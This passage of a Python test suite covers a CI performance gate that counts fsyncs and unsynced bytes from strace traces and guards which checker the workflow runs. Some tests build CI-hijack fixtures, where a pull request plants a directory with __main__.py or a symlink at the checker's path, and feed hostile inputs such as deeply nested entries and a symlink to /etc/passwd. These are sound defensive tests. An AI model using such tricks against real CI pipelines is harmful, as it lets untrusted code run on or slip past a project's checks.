    accept = "1  accept4(3<socket:[1]>, NULL, NULL, SOCK_CLOEXEC) = {}<socket:[{}]>"
    lines = [accept.format(6, 2), accept.format(7, 3)]
    for i in range(puts):
        lines += ["2  " + {
            "file": f'pwrite64(4</d/io.fennec>, ""..., 550, {32 + 550 * i}) = 550',
            "log": f'pwrite64(5</d/io.fennec.sync>, ""..., 581, {4096 + 581 * i}) = 581',
            "sync": "fdatasync(5</d/io.fennec.sync>) = 0",
            "answer": "writev(7<socket:[3]>, [...], 2) = 153",
        }[step] for step in steps]
    return lines + ["2  " + line for line in end] + [accept.format(8, 4)]


def unsynced(lines):
    """Each file's bytes unsynced at an answer, as `io_counts` reads them."""
    counts, _ = gate.io_counts(lines, "/d")
    return {f: c["unsynced"] for f, c in counts["files"].items() if c["unsynced"]}


class Order(unittest.TestCase):
    """The order of a write and its sync: at each write to a socket -- an
    answer -- the bytes written to each file since its last durable sync,
    each byte once. A record answered before it is durable moves no other
    count: the same writes, the same syncs."""

    def test_a_write_synced_before_its_answer_is_none(self):
        # The review's three, as the server's thread makes them: the log's
        # record written, synced, answered -- the database's own record
        # left to the log, by design, at every answer.
        self.assertEqual(unsynced(answered_trace()), {"io.fennec": 4 * 550})
        # Synced before it was written, then answered; or answered before
        # its sync: the log's record not durable when the client heard.
        self.assertEqual(unsynced(answered_trace(steps=("file", "sync", "log", "answer"))),
                         {"io.fennec": 4 * 550, "io.fennec.sync": 4 * 581})
        self.assertEqual(unsynced(answered_trace(steps=("file", "log", "answer", "sync"))),
                         {"io.fennec": 4 * 550, "io.fennec.sync": 4 * 581})

    def test_a_sync_before_its_write_fails_with_no_entry(self):
        res = traced("io-put", answered_trace(), answered_trace(steps=("file", "sync", "log", "answer")))
        base, head = res["workloads"]["io-put"]["base"][0], res["workloads"]["io-put"]["head"][0]
        for k in ("fsyncs", "writes", "written"):
            self.assertEqual(base[k], head[k], k)
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertEqual(v["io-put"], "FAILED: unsynced of `io.fennec.sync` 0 → 2,324 (from none)")
        _, failed = io_verdicts(res, [io_entry(metric="unsynced", most="+2324", file="io.fennec.sync")])
        self.assertFalse(failed)
        res = traced("io-put", answered_trace(), answered_trace(steps=("file", "log", "answer", "sync")))
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("unsynced of `io.fennec.sync` 0 → 2,324", v["io-put"])

    def test_each_byte_counts_once_however_the_answer_is_written(self):
        # An answer in two writes, a send among them, counts the database's
        # bytes once: a change to how the server writes its answers moves
        # no file's count.
        two = ("file", "log", "sync", "answer", "answer")
        self.assertEqual(unsynced(answered_trace(steps=two)), {"io.fennec": 4 * 550})
        sent = answered_trace(steps=("file", "log", "sync"))
        sent.insert(-1, "2  sendto(7<socket:[3]>, \"\"..., 153, MSG_NOSIGNAL, NULL, 0) = 153")
        self.assertEqual(unsynced(sent), {"io.fennec": 4 * 550})
        # A write to a pipe -- the log -- or a failed one is no answer.
        quiet = answered_trace(steps=("file", "log", "sync"),
                               end=['write(2<pipe:[9]>, ""..., 40) = 40', "writev(7<socket:[3]>, [...], 2) = -1 EPIPE (Broken pipe)"])
        self.assertEqual(unsynced(quiet), {})

    def test_a_sync_clears_its_own_file_and_a_rename_carries_it(self):
        lines = [
            '2  pwrite64(4</d/io.fennec>, ""..., 550, 32) = 550',
            '2  pwrite64(9</d/io.fennec.beside>, ""..., 100, 0) = 100',
            "2  fdatasync(5</d/io.fennec.sync>) = 0",
            '2  renameat(AT_FDCWD</d>, "io.fennec.beside", AT_FDCWD</d>, "io.fennec.next") = 0',
            "2  writev(7<socket:[3]>, [...], 2) = 153",
            '2  pwrite64(9</d/io.fennec.next>, ""..., 10, 100) = 10',
            "2  syncfs(9</d/io.fennec.next>) = 0",
            '2  pwrite64(4</d/io.fennec>, ""..., 20, 582) = 20',
            '2  unlinkat(AT_FDCWD</d>, "io.fennec", 0) = 0',
            "2  writev(7<socket:[3]>, [...], 2) = 153",
        ]
        accept = "1  accept4(3<socket:[1]>, NULL, NULL, SOCK_CLOEXEC) = {}<socket:[{}]>"
        trace_ = [accept.format(6, 2), accept.format(7, 3), *lines, accept.format(8, 4)]
        # Another file's sync clears nothing; a rename carries what was not
        # durable to the new name; a syncfs clears every file; an unlinked
        # file's bytes are no answer's.
        self.assertEqual(unsynced(trace_), {"io.fennec": 550, "io.fennec.next": 100})

    def test_outside_the_stretch_nothing_counts(self):
        lines = answered_trace(steps=("file", "log", "answer", "sync"))
        counts, _ = gate.io_counts(lines[:1] + lines[2:-1] + [lines[1], lines[-1]], "/d")
        self.assertEqual(counts["unsynced"], 0)

    def test_an_answer_counts_where_it_began(self):
        # The client reads an answer's bytes inside the call and then
        # connects again -- the driver's next connection, the stretch's end
        # -- so on a loaded runner strace can print that accept's return
        # before the answer's. Placed at its return, io-batch's one answer
        # fell past the stretch and its 23,883 bytes read as none: runs of
        # one build differing on a required check. Its beginning is printed
        # before the call runs, so before the client can connect.
        d = "/tmp/perf-gate-io-k8txs89e/io-batch.lcotepa4"
        lines = trace("io-batch.strace")
        whole, _ = gate.io_counts(lines, d)
        at = next(i for i, line in enumerate(lines) if line.startswith("1438  writev(7<socket:[30735]>"))
        self.assertTrue(lines[at + 1].startswith("1432  <... accept4 resumed>"), lines[at + 1])
        late = lines[:at] + ["1438  writev(7<socket:[30735]>, [...], 2 <unfinished ...>", lines[at + 1],
                             "1438  <... writev resumed>) = 15236"] + lines[at + 2:]
        counts, taken = gate.io_counts(late, d)
        self.assertEqual(taken, 3)
        self.assertEqual(counts["unsynced"], 23_883)
        self.assertEqual(counts, whole)
        # On an io-put's lines, the driver's accept printed whole or resumed
        # from its wait: the last answer resumed after it counts as the one
        # resumed before it.
        lines = answered_trace()
        before = gate.io_counts(lines, "/d")
        self.assertEqual(unsynced(lines), {"io.fennec": 4 * 550})
        last, end = lines[-2], lines[-1]
        self.assertTrue(last.startswith("2  writev(7<socket:[3]>") and "accept4" in end)
        split = ["2  writev(7<socket:[3]>, [...], 2 <unfinished ...>", "2  <... writev resumed>) = 153"]
        waited = ["1  accept4(3<socket:[1]>, NULL, NULL, SOCK_CLOEXEC <unfinished ...>",
                  "1  <... accept4 resumed>) = 8<socket:[4]>"]
        for name, trace_ in (
            ("accept whole", lines[:-2] + [split[0], end, split[1]]),
            ("accept resumed", lines[:2] + [waited[0]] + lines[2:-2] + [split[0], waited[1], split[1]]),
        ):
            with self.subTest(name):
                self.assertEqual(gate.io_counts(trace_, "/d"), before)
        # And at the stretch's start: the setup's last answer resumed after
        # the workload's accept is the setup's, its bytes none of the
        # workload's however its lines fall.
        setup = ['2  pwrite64(4</d/io.fennec>, ""..., 32, 0) = 32',
                 "2  writev(6<socket:[2]>, [...], 2 <unfinished ...>", "2  <... writev resumed>) = 10"]
        early = lines[:1] + setup + lines[1:]
        straddled = lines[:1] + setup[:2] + lines[1:2] + setup[2:] + lines[2:]
        self.assertEqual(gate.io_counts(straddled, "/d"), gate.io_counts(early, "/d"))
        self.assertEqual(gate.io_counts(early, "/d"), before)

    def test_a_sync_counts_where_it_returned_whatever_another_thread_prints(self):
        # A sync another thread's lines interleave -- the next accept's
        # wait, a log line -- counts where it returned: before its answer
        # began, the record was durable however the lines around it fall.
        lines = answered_trace()
        i = max(i for i, line in enumerate(lines) if line.startswith("2  fdatasync("))
        self.assertTrue(lines[i + 1].startswith("2  writev("))
        interleaved = lines[:i] + ["3  fdatasync(5</d/io.fennec.sync> <unfinished ...>",
                                   "1  accept4(3<socket:[1]>, NULL, NULL, SOCK_CLOEXEC <unfinished ...>",
                                   '4  write(2<pipe:[9]>, ""..., 40) = 40',
                                   "3  <... fdatasync resumed>) = 0"] + lines[i + 1:-1] + [
                                   "1  <... accept4 resumed>) = 8<socket:[4]>"]
        self.assertEqual(gate.io_counts(interleaved, "/d"), gate.io_counts(lines, "/d"))
        # Still in flight when its answer began -- a server that did not
        # wait for it -- the record was not durable when the client could
        # read the answer, whichever of the two returns strace printed
        # first: read at both returns, the order of those two lines decided
        # the count.
        sync, began = "3  fdatasync(5</d/io.fennec.sync> <unfinished ...>", "2  writev(7<socket:[3]>, [...], 2 <unfinished ...>"
        synced, answered = "3  <... fdatasync resumed>) = 0", "2  <... writev resumed>) = 153"
        first = lines[:i] + [sync, began, synced, answered] + lines[i + 2:]
        second = lines[:i] + [sync, began, answered, synced] + lines[i + 2:]
        self.assertEqual(unsynced(first), {"io.fennec": 4 * 550, "io.fennec.sync": 581})
        self.assertEqual(gate.io_counts(first, "/d"), gate.io_counts(second, "/d"))
        self.assertEqual(gate.io_counts(first, "/d")[0]["fsyncs"], 4)


class Unseen(unittest.TestCase):
    """What the trace cannot judge is refused rather than dropped: an
    `ioctl` making a file's writes durable, `__O_SYNC` alone, a counted
    call on a descriptor or in a directory strace did not name."""

    def with_line(self, line, at="stretch"):
        lines = trace("hand-written.strace")
        i = next(i for i, l in enumerate(lines) if l.startswith("41    rename(" if at == "stretch" else "40    accept4("))
        return gate.io_counts(lines[:i] + ["41    " + line] + lines[i:], "/tmp/hw")

    def test_an_ioctl_that_makes_writes_durable_is_refused(self):
        for line, request in (
            ("ioctl(4</tmp/hw/data>, FS_IOC_SETFLAGS, [FS_SYNC_FL]) = 0", "FS_IOC_SETFLAGS"),
            ("ioctl(4</tmp/hw/data>, FS_IOC_FSSETXATTR, {fsx_xflags=FS_XFLAG_SYNC}) = 0", "FS_IOC_FSSETXATTR"),
            ("ioctl(8</tmp/hw/dst>, FICLONE, 7) = 0", "FICLONE"),
        ):
            for at in ("stretch", "start"):
                with self.subTest(request=request, at=at), self.assertRaises(RuntimeError) as e:
                    self.with_line(line, at)
                self.assertIn(f"by {request}", str(e.exception))
        # Of a file outside the data directory, a socket's, or refused by the
        # kernel: passed over.
        for line in ("ioctl(15</etc/x>, FS_IOC_SETFLAGS, [FS_SYNC_FL]) = 0", "ioctl(6<socket:[102]>, FIONBIO, [1]) = 0",
                     "ioctl(4</tmp/hw/data>, FS_IOC_SETFLAGS, [FS_SYNC_FL]) = -1 ENOTTY (Inappropriate ioctl for device)"):
            with self.subTest(line=line):
                self.assertEqual(self.with_line(line)[0]["fsyncs"], 4)

    def test_the_bit_o_sync_adds_alone_is_refused(self):
        with self.assertRaises(RuntimeError) as e:
            self.with_line('openat(AT_FDCWD</tmp/hw>, "data", O_RDWR|__O_SYNC|O_CLOEXEC) = 4</tmp/hw/data>', "start")
        self.assertIn("with __O_SYNC", str(e.exception))
        self.assertEqual(gate.strace_flags("O_RDWR|__O_SYNC|O_CLOEXEC", after_path=False),
                         {"O_RDWR", "__O_SYNC", "O_CLOEXEC"})

    def test_a_counted_call_strace_did_not_name_fails_the_run(self):
        # Dropped, it would agree with itself on both sides.
        for line in ("fsync(9) = 0", 'write(9, ""..., 10) = 10', "fdatasync(9) = -1 EBADF (Bad file descriptor)",
                     "ftruncate(9, 0) = 0", 'unlinkat(9, "x", 0) = 0', 'renameat(9, "a", 9, "b") = 0',
                     'openat(9, "x", O_RDWR|O_CREAT, 0644) = -1 ENOENT (No such file or directory)',
                     'sendto(9, ""..., 10, MSG_NOSIGNAL, NULL, 0) = 10', "fcntl(9, F_SETFL, O_RDWR|O_DIRECT) = 0"):
            with self.subTest(line=line), self.assertRaises(RuntimeError) as e:
                self.with_line(line)
            self.assertIn("which strace did not name", str(e.exception))
        # Outside the stretch nothing is counted: passed over, but a flag
        # that would make every later write durable.
        self.assertEqual(self.with_line("fsync(9) = 0", "start")[0]["fsyncs"], 4)
        with self.assertRaises(RuntimeError):
            self.with_line("fcntl(9, F_SETFL, O_RDWR|O_DIRECT) = 0", "start")

    def test_a_node_or_a_symbolic_link_made_is_a_file_made(self):
        counts, _ = self.with_line('symlinkat("data", AT_FDCWD</tmp/hw>, "data.link") = 0')
        self.assertEqual(counts["files"]["data.link"]["creates"], 1)
        counts, _ = self.with_line('mknodat(AT_FDCWD</tmp/hw>, "node", S_IFREG|0644) = 0')
        self.assertEqual(counts["files"]["node"]["creates"], 1)
        counts, _ = self.with_line('symlink("/etc/passwd", "/tmp/hw/l") = 0')
        self.assertEqual(counts["files"]["l"]["creates"], 1)

    def test_a_failure_is_judged_by_its_call_and_file(self):
        # A failed write swapped for a failed fsync of another file: the
        # same total, two moves.
        base = put_trace(end=['write(4</d/io.fennec>, ""..., 8) = -1 ENOSPC (No space left on device)'])
        head = put_trace(end=["fsync(5</d/io.fennec.sync>) = -1 EIO (Input/output error)"])
        res = traced("io-put", base, head)
        self.assertEqual(res["workloads"]["io-put"]["base"][0]["failed"], res["workloads"]["io-put"]["head"][0]["failed"])
        v, failed = io_verdicts(res)
        self.assertTrue(failed)
        self.assertIn("write of `io.fennec` that failed 1 → 0 (-100.0%)", v["io-put"])
        self.assertIn("fsync of `io.fennec.sync` that failed 0 → 1 (from none)", v["io-put"])
        entries = [io_entry(metric="failed", most="-1", call="write"),
                   io_entry(metric="failed", most="+1", file="io.fennec.sync", call="fsync")]
        _, failed = io_verdicts(res, entries)
        self.assertFalse(failed)
        gate.checked(entries)
        with self.assertRaises(ValueError):
            gate.checked([io_entry(metric="failed", most="+1", call="accept4")])


class EntriesRead(unittest.TestCase):
    """A malformed entries file is a refusal in words, never a traceback;
    an entry says the move it lets through."""

    def test_a_malformed_entries_file_is_refused_in_words(self):
        with tempfile.TemporaryDirectory() as d:
            res = os.path.join(d, "io.json")
            with open(res, "w", encoding="utf-8") as f:
                json.dump(io_results(), f)
            for text in (
                "PERF_ACCEPTED = [\n",
                "PERF_ACCEPTED = [" * 200_000 + "]" * 200_000 + "\n",
                "PERF_ACCEPTED = [{'workload': 'io-put', 'metric': 'fsyncs', 'file': 'io.fennec', 'call': ['fsync'], "
                f"'most': '+1', 'reason': {REASON!r}}}]\n",
                "PERF_ACCEPTED = [{'workload': 'io-put', 'metric': ['fsyncs'], 'most': '+1', "
                f"'reason': {REASON!r}}}]\n",
                "PERF_ACCEPTED = f()\n",
                "x = 1\x00\nPERF_ACCEPTED = []\n",
            ):
                with self.subTest(text=text[:60]):
                    src = os.path.join(d, "perf_gate.py")
                    with open(src, "w", encoding="utf-8") as f:
                        f.write(text)
                    out = io.StringIO()
                    with contextlib.redirect_stdout(out):
                        code = gate.main(["check", res, "--accepted-from", src])
                    self.assertEqual(code, 1)
                    self.assertIn("refused its input", out.getvalue())

    def test_an_entry_says_the_move_it_lets_through(self):
        # Exact counts: an entry of +500 for a move of +1 would leave room
        # a later change could take unseen.
        res = io_results(**{"io-put": fsyncs_of("io.fennec", 3)})
        v, failed = io_verdicts(res, [io_entry(most="+500")])
        self.assertTrue(failed)
        self.assertIn("which its entries (`+500`) do not let through -- an entry names the move it lets through, "
                      "and `+500` is larger than this one (+1)", v["io-put"])
        _, failed = io_verdicts(res, [io_entry(most="+1")])
        self.assertFalse(failed)
        v, failed = io_verdicts(res, [io_entry(most="+100%")])
        self.assertTrue(failed)
        self.assertIn("`+100%` is larger than this one (+1, +50%)", v["io-put"])
        _, failed = io_verdicts(res, [io_entry(most="+50%")])
        self.assertFalse(failed)
        # A share to the decimals it gives.
        self.assertTrue(gate.io_lets("+0.00019%", 4_199_800, 4_199_808))
        self.assertTrue(gate.io_lets("+0.0002%", 4_199_800, 4_199_808))
        self.assertFalse(gate.io_lets("+0.001%", 4_199_800, 4_199_808))
        self.assertFalse(gate.io_lets("+1%", 4_400, 4_408))


# The jobs that count and judge the I/O, x86_64's: the arm64 leg counts
# the instructions alone.
IO_JOBS = ("perf-count", "perf")


def ci_jobs():
    """The perf jobs of the workflow, each its lines but comments and blank
    ones (`jobs_of`)."""
    with open(os.path.join(os.path.dirname(HERE), gate.WORKFLOW), encoding="utf-8") as f:
        return gate.jobs_of(f.read())


def steps_of(job):
    """A job's steps as `jobs_of` gives its lines: {name: the step's lines}."""
    out, name = {}, None
    for line in job.splitlines():
        m = re.match(r"^      - (?:name: (.*)|uses: .*)$", line)
        if m:
            name = m.group(1) or line.strip()
            out[name] = []
        if name:
            out[name].append(line)
    return {k: "\n".join(v) for k, v in out.items()}


class Checker(unittest.TestCase):
    """Which checker counts and judges the I/O: the base's, but where the
    base's own gate.rs mentions no IO_WORKLOADS -- the pull request that
    brought them -- whatever the base's checker can run; chosen in both
    jobs by a grep of the base's gate.rs, no Python of the change's."""

    # Each job's two lines: the base's checker, unless grep read the base's
    # program and found no mention.
    CHOICE = re.compile(r"^ *checker=\S+\n *grep [^\n]*$", re.M)

    def test_the_base_wherever_its_program_mentions_them(self):
        self.assertEqual(gate.io_checker(GATE_RS), "base")
        self.assertEqual(gate.io_checker(GATE_RS.split("const IO_WORKLOADS")[0]), "this tree")
        self.assertEqual(gate.io_checker(""), "this tree")
        # However the table is spelt, or a comment naming it: the base's.
        for source in ("// no const IO_WORKLOADS here\n", "pub const IO_WORKLOADS: &[] = &[];\n",
                       "pub(crate) const IO_WORKLOADS: &[] = &[];\n", "static IO_WORKLOADS: &[] = &[];\n"):
            with self.subTest(source):
                self.assertEqual(gate.io_checker(source), "base")

    def test_both_jobs_choose_it_by_a_grep_held_to_io_checker(self):
        # The jobs' own two lines, run by bash as the runner runs them,
        # choose as `io_checker` does for every program: a pull request's
        # edit of the checker's dispatch, or of `io_checker`, chooses
        # nothing, and the two cannot drift. The first version asked the
        # base's checker for `io --help` and fell back where it failed; the
        # second ran this tree's `perf_gate.py io-checker`, the pull
        # request's Python; the third grepped for `const IO_WORKLOADS` at a
        # line's start, which read a `pub const` table as none.
        with open(os.path.join(os.path.dirname(HERE), gate.PROGRAM), encoding="utf-8") as f:
            committed = f.read()
        programs = [
            GATE_RS, GATE_RS.split("const IO_WORKLOADS")[0], "", "// no const IO_WORKLOADS here\n",
            "    const IO_WORKLOADS: &[(&str, usize, IoPhase, IoPhase)] = &[\n",
            "const IO_WORKLOADS_OLD: &[(&str, usize)] = &[];\n", "pub const IO_WORKLOADS: &[] = &[];\n",
            "pub(crate) const IO_WORKLOADS: &[] = &[];\n", "static IO_WORKLOADS: &[] = &[];\n",
            "const WORKLOADS: &[] = &[];\n", committed,
        ]
        chosen = {}
        with tempfile.TemporaryDirectory() as d:
            env = dict(os.environ, RUNNER_TEMP=d)
            program = os.path.join(d, "base_gate.rs")
            for job, text in ci_jobs().items():
                if job not in IO_JOBS:
                    continue
                with self.subTest(job):
                    found = self.CHOICE.findall(text)
                    self.assertEqual(len(found), 1, text)
                    lines = textwrap.dedent(found[0]) + "\n"
                    chosen[job] = lines
                    self.assertIn('"$RUNNER_TEMP/base_gate.rs"', lines)
                    self.assertNotIn("io-checker", text)
                    self.assertNotIn("--help", text)
                    # No step runs this tree's checker: only where the base
                    # mentions no I/O workload is it `$checker`.
                    self.assertIsNone(re.search(r"python3[^\n]* tools/perf_gate\.py", text), text)
                    for source in programs:
                        with open(program, "w", encoding="utf-8") as f:
                            f.write(source)
                        ran = subprocess.run(["bash", "--noprofile", "--norc", "-e", "-c", lines + 'echo "$checker"\n'],
                                             env=env, capture_output=True, text=True, check=True)
                        want = "tools/perf_gate_base.py" if gate.io_checker(source) == "base" else "tools/perf_gate.py"
                        self.assertEqual(ran.stdout.strip(), want, source[:200])
                    # A program grep cannot read chooses the base's checker,
                    # which then fails on it: never this tree's.
                    os.unlink(program)
                    os.mkdir(program)
                    ran = subprocess.run(["bash", "--noprofile", "--norc", "-e", "-c", lines + 'echo "$checker"\n'],
                                         env=env, capture_output=True, text=True, check=True)
                    self.assertEqual(ran.stdout.strip(), "tools/perf_gate_base.py")
                    os.rmdir(program)
        self.assertEqual(len(set(chosen.values())), 1, chosen)
        self.assertEqual(set(chosen), set(IO_JOBS))

    def test_the_arm64_leg_counts_and_judges_as_x86_64_does(self):
        # The same steps but the target, the runner and the I/O: an edit of
        # one leg's checker or judgement that the other lacks fails here.
        jobs = ci_jobs()
        x86, arm = steps_of(jobs["perf-count"]), steps_of(jobs["perf-count-arm64"])
        judge, arm_judge = steps_of(jobs["perf"]), steps_of(jobs["perf-arm64"])
        for step in ("The base's checker", "Whether the change reaches what the gate builds"):
            self.assertEqual(x86[step], arm[step])
        for step in ("The base's checker and program", "Whether the change reaches what the gate builds",
                     "Hold them to the base's, by the base's checker"):
            self.assertEqual(judge[step].replace("perf (count)", "perf (count, arm64)"), arm_judge[step])
        count = "Count each workload's instructions and heap in the base's build and this one's"
        self.assertEqual(run_script(arm[count]),
                         run_script(x86[count]).replace("x86_64", "aarch64").replace(" --keep", ""))
        self.assertIn("runs-on: ubuntu-24.04-arm", jobs["perf-count-arm64"])
        self.assertIn("name: perf (instructions, arm64)", jobs["perf-arm64"])
        self.assertIn("needs: perf-count-arm64", jobs["perf-arm64"])
        self.assertIn("name: perf-results-arm64", arm_judge["The count's results"])

    def test_the_arm64_leg_counts_no_io_and_runs_no_checker_of_this_trees(self):
        # It counts and judges the instructions alone, by the base's
        # checker: no grep chooses this tree's, and no I/O artifact is
        # made or read.
        for job, text in ci_jobs().items():
            if job in IO_JOBS:
                continue
            with self.subTest(job):
                self.assertEqual(self.CHOICE.findall(text), [])
                self.assertIsNone(re.search(r"python3[^\n]* tools/perf_gate\.py", text), text)
                self.assertNotIn("perf-io-results", text)
                self.assertNotIn("x86_64", text)
                self.assertIn("tools/perf_gate_base.py", text)


class KeptApart(unittest.TestCase):
    """The count job's two sets of results: the I/O counted whatever became
    of the instructions, and each kept in an artifact of its own, which
    the judge downloads apart -- never one uploaded again over the other."""

    def test_the_io_is_counted_and_kept_whatever_became_of_the_instructions(self):
        steps = steps_of(ci_jobs()["perf-count"])
        count = steps["Count each I/O workload's fsyncs, renames and bytes written against the base's server and this one's"]
        keep = steps["Keep the I/O results beside them"]
        for step in (count, keep):
            self.assertIn("if: ${{ !cancelled() && steps.reach.outputs.built == 'true' }}", step)
        kept = steps["Keep the results for the judgement"]
        self.assertIn("name: perf-results", kept)
        self.assertIn("name: perf-io-results", keep)
        self.assertNotIn("results.json", keep)
        self.assertNotIn("overwrite", ci_jobs()["perf-count"])

    def test_the_judge_downloads_each_apart(self):
        # Each into a directory of its own, which holds nothing else the
        # judge reads: an artifact carrying a `base_gate.rs`, unpacked
        # beside the base's, would have chosen this tree's checker.
        job = ci_jobs()["perf"]
        steps = steps_of(job)
        paths = []
        for step, name, where in (("The count's results", "perf-results", "count"),
                                  ("The I/O count's results", "perf-io-results", "io")):
            with self.subTest(step):
                self.assertIn(f"name: {name}", steps[step])
                self.assertIn("continue-on-error: true", steps[step])
                self.assertIn("!cancelled()", steps[step])
                self.assertIn(f"path: ${{{{ runner.temp }}}}/judge/{where}\n", steps[step] + "\n")
                paths.append(f"$RUNNER_TEMP/judge/{where}/")
        for read in re.findall(r'"(\$RUNNER_TEMP/[^"]+)"', job):
            with self.subTest(read=read):
                inside = [p for p in paths if read.startswith(p)]
                if read.endswith(("results.json", "io.json")):
                    self.assertEqual(len(inside), 1, read)
                else:
                    self.assertEqual(inside, [], read)


def run_script(step):
    """A step's `run:` as the runner hands it to bash: the block under
    `run: |`, its indentation taken off, or the one line after `run:`;
    None where the step runs nothing (a `uses:`)."""
    lines = step.splitlines()
    for i, line in enumerate(lines):
        m = re.match(r"^( *)run: ?(.*)$", line)
        if not m:
            continue
        if m.group(2).strip() != "|":
            return m.group(2) + "\n"
        body = []
        for more in lines[i + 1:]:
            # A blank line inside the block is the script's (`yaml_lines`
            # keeps it), and ends nothing.
            if more.strip() and len(more) - len(more.lstrip()) <= len(m.group(1)):
                break
            body.append(more)
        return textwrap.dedent("\n".join(body).rstrip("\n")) + "\n"
    return None


# A checker each side of a scratch repository commits: what it prints says
# whose ran.
STUB_CHECKER = 'import sys\nprint("{who} CHECKER RAN", *sys.argv[1:])\nPERF_ACCEPTED = []\n'


class TheBasesChecker(unittest.TestCase):
    """Where both jobs write the base's checker, and which they run: the
    base's file as git reads it, this tree's only where git says the base
    has none -- never chosen by what the pull request's tree put at the
    path the copy is written to, nor by a git error. Each job's own first
    steps run under bash, as the runner runs them, in a scratch repository
    whose HEAD is the pull request on its base (HEAD^1)."""

    # Each job's steps up to its first run of the copy.
    FIRST = {
        "perf-count": ("The base's checker", "Whether the change reaches what the gate builds"),
        "perf": ("The base's checker and program", "The gate's own files this change edits, for the owner",
                 "Whether the change reaches what the gate builds"),
        "perf-count-arm64": ("The base's checker", "Whether the change reaches what the gate builds"),
        "perf-arm64": ("The base's checker and program", "Whether the change reaches what the gate builds"),
    }

    def setUp(self):
        self.dir = tempfile.TemporaryDirectory()
        self.addCleanup(self.dir.cleanup)
        self.repo = os.path.join(self.dir.name, "repo")
        self.temp = os.path.join(self.dir.name, "runner-temp")
        os.makedirs(self.repo)

    def sh(self, *args):
        return subprocess.run(["git", *args], cwd=self.repo, capture_output=True, text=True, check=True).stdout.strip()

    def commit(self, files=(), links=(), dirs=()):
        """A commit of `files` ({path: text}), `links` ({path: target}) and
        `dirs` ({path: {name: text}}) over the last: its id."""
        if not os.path.isdir(os.path.join(self.repo, ".git")):
            self.sh("init", "-q", "-b", "main")
            self.sh("config", "user.email", "gate@example.com")
            self.sh("config", "user.name", "gate")
        for path, text in dict(files).items():
            full = os.path.join(self.repo, path)
            os.makedirs(os.path.dirname(full), exist_ok=True)
            with open(full, "w", encoding="utf-8") as f:
                f.write(text)
        for path, target in dict(links).items():
            full = os.path.join(self.repo, path)
            os.makedirs(os.path.dirname(full), exist_ok=True)
            os.symlink(target, full)
        for path, inside in dict(dirs).items():
            for name, text in inside.items():
                full = os.path.join(self.repo, path, name)
                os.makedirs(os.path.dirname(full), exist_ok=True)
                with open(full, "w", encoding="utf-8") as f:
                    f.write(text)
        self.sh("add", "-A")
        self.sh("-c", "commit.gpgsign=false", "commit", "-q", "--allow-empty", "-m", "change")
        return self.sh("rev-parse", "HEAD")

    def base_and_head(self, base=True, **head):
        """A base committing its checker (or none) and README, and a pull
        request on it committing its own checker and `head`'s files."""
        files = {"README.md": "x\n"}
        if base:
            files[gate.CHECKER] = STUB_CHECKER.format(who="BASE")
        self.commit(files)
        self.commit({gate.CHECKER: STUB_CHECKER.format(who="HEAD"), **head.pop("files", {})}, **head)

    def run_job(self, job):
        """The job's first steps (FIRST) in the repository, as the runner
        runs them -- `bash -e`, stopping at the first that fails: (its exit
        status, all they printed)."""
        os.makedirs(self.temp, exist_ok=True)
        env = dict(os.environ, RUNNER_TEMP=self.temp, GITHUB_OUTPUT=os.path.join(self.temp, "output"),
                   GITHUB_STEP_SUMMARY=os.path.join(self.temp, "summary"))
        steps, said = steps_of(ci_jobs()[job]), []
        for name in self.FIRST[job]:
            p = subprocess.run(["bash", "--noprofile", "--norc", "-e", "-c", run_script(steps[name])],
                               cwd=self.repo, env=env, capture_output=True, text=True)
            said.append(f"[{name}]\n{p.stdout}{p.stderr}")
            if p.returncode:
                return p.returncode, "\n".join(said)
        return 0, "\n".join(said)

    def assertRefused(self, job, *words):
        """The job failed, ran nothing of the pull request's, and said why."""
        code, said = self.run_job(job)
        for theirs in ("HEAD CHECKER RAN", "HEAD CODE RAN"):
            self.assertNotIn(theirs, said)
        self.assertNotEqual(code, 0, said)
        for w in words:
            self.assertIn(w, said)
        return said

    def test_a_directory_at_the_path_runs_nothing_of_the_pull_requests(self):
        # The pull request commits a directory where the copy is written,
        # its `__main__.py` what `python3 tools/perf_gate_base.py` would run.
        # Before the base alone chose, the write failed into it ("is a
        # directory"), this tree's checker was copied in, and every later
        # call ran the pull request's own `__main__.py`.
        self.base_and_head(dirs={"tools/perf_gate_base.py": {"__main__.py": 'print("HEAD CODE RAN")\n'}})
        for job in self.FIRST:
            with self.subTest(job):
                self.assertRefused(job, "tools/perf_gate_base.py", "::error")

    def test_a_link_at_the_path_runs_nothing_of_the_pull_requests(self):
        # A link to /dev/null took the base's copy and ran nothing: no
        # `built=`, every judging step skipped, the job green.
        self.base_and_head(links={"tools/perf_gate_base.py": "/dev/null"})
        for job in self.FIRST:
            with self.subTest(job):
                self.assertRefused(job, "tools/perf_gate_base.py", "::error")
        # And `tools/` itself a link: the copy written through it.
        self.dir.cleanup()
        os.makedirs(self.repo)
        self.commit({"README.md": "x\n", gate.CHECKER: STUB_CHECKER.format(who="BASE")})
        self.sh("rm", "-q", "-r", "tools")
        self.commit({"elsewhere/perf_gate.py": STUB_CHECKER.format(who="HEAD")}, links={"tools": "elsewhere"})
        for job in self.FIRST:
            with self.subTest(job, tools="a link"):
                self.assertRefused(job, "tools", "::error")

    def test_this_trees_copy_only_where_the_base_has_none(self):
        # The bootstrap: a base before the checker, whose pull request is
        # counted by its own -- and only then.
        self.base_and_head(base=False)
        for job in self.FIRST:
            with self.subTest(job):
                code, said = self.run_job(job)
                self.assertEqual(code, 0, said)
                self.assertIn("HEAD CHECKER RAN", said)
                self.assertNotIn("BASE CHECKER RAN", said)
        self.dir.cleanup()
        os.makedirs(self.repo)
        self.base_and_head()
        for job in self.FIRST:
            with self.subTest(job, base="has one"):
                code, said = self.run_job(job)
                self.assertEqual(code, 0, said)
                self.assertIn("BASE CHECKER RAN", said)
                self.assertNotIn("HEAD CHECKER RAN", said)

    def test_a_git_error_is_no_base_without_a_checker(self):
        # A base git cannot read is no base without a checker: no parent
        # (a checkout one commit deep), or the base's checker's object
        # missing. Before, any failure of the write fell back to this tree's.
        self.commit({"README.md": "x\n", gate.CHECKER: STUB_CHECKER.format(who="HEAD")})
        for job in self.FIRST:
            with self.subTest(job, base="none"):
                self.assertRefused(job, "::error")
        self.dir.cleanup()
        os.makedirs(self.repo)
        self.base_and_head()
        blob = self.sh("rev-parse", f"HEAD^1:{gate.CHECKER}")
        os.unlink(os.path.join(self.repo, ".git", "objects", blob[:2], blob[2:]))
        for job in self.FIRST:
            with self.subTest(job, base="its checker unreadable"):
                self.assertRefused(job, "::error")

